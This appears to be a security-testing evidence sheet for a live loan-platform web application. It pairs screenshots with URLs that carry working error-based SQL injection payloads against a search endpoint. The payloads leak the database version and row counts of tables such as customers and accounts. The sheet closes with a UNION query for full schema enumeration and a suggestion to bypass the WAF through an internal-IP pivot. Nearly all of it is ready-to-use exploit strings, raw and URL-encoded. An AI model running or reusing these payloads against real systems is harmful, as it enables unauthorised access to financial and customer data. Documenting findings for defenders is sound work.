# Task 1 — raw browser screenshots → exact URLs

Real Chromium (Chrome for Testing) hitting the live server, authenticated as **sarthi.darji8**.
Paste any URL below into Chrome (after logging in once at https://s15.loan.flexicred.world/login)
to reproduce the shot with the address bar visible.

| Screenshot | URL |
|---|---|
| `1_normal_search.png` | `https://s15.loan.flexicred.world/api/requests/search?q=Demo` |
| `2_empty_no_input.png` | `https://s15.loan.flexicred.world/api/requests/search?q=` |
| `3_quote_sqlerror.png` | `https://s15.loan.flexicred.world/api/requests/search?q='` |
| `4_extractvalue_ver.png` | `https://s15.loan.flexicred.world/api/requests/search?q=x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,@@version)))#` |

URL-encoded form of #4:
`https://s15.loan.flexicred.world/api/requests/search?q=x'%20ORDER%20BY%20(SELECT%20EXTRACTVALUE(1%2CCONCAT(0x7e%2C%40%40version)))%23`

Note: #3 and #4 return HTTP 500. The browser renders Spring's Whitelabel error page, which (on this build) prints the full reflected SQL and stack trace — that is the raw proof.

---

## Table enumeration (error-based COUNT leak)

Each URL leaks a table's row count inside `XPATH syntax error: '~<count>'` (HTTP 500). This is how the
`EXISTS loan_requests rows=57` etc. results were obtained (the WAF blocks `information_schema`, so tables
were confirmed by name + `COUNT(*)`). Payload shape:
`x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,(SELECT COUNT(*) FROM shop_s15.<table>))))#`

| Screenshot | Table | rows | URL |
|---|---|---|---|
| `5_table_1_loan_requests.png` | loan_requests | 57 | `https://s15.loan.flexicred.world/api/requests/search?q=x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,(SELECT COUNT(*) FROM shop_s15.loan_requests))))#` |
| `5_table_2_customers.png` | customers | 25 | `https://s15.loan.flexicred.world/api/requests/search?q=x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,(SELECT COUNT(*) FROM shop_s15.customers))))#` |
| `5_table_3_notifications.png` | notifications | 44 | `https://s15.loan.flexicred.world/api/requests/search?q=x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,(SELECT COUNT(*) FROM shop_s15.notifications))))#` |
| `5_table_4_accounts.png` | accounts | 26 | `https://s15.loan.flexicred.world/api/requests/search?q=x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,(SELECT COUNT(*) FROM shop_s15.accounts))))#` |

URL-encoded form (customers example):
`https://s15.loan.flexicred.world/api/requests/search?q=x%27%20ORDER%20BY%20%28SELECT%20EXTRACTVALUE%281%2CCONCAT%280x7e%2C%28SELECT%20COUNT%28%2A%29%20FROM%20shop_s15.customers%29%29%29%29%23`

> To enumerate the FULL table list (not just confirmed names), use the internal-IP pivot (no WAF), then:
> `' UNION SELECT table_name,table_schema,3,4,5,6 FROM information_schema.tables WHERE table_schema=database()-- -`
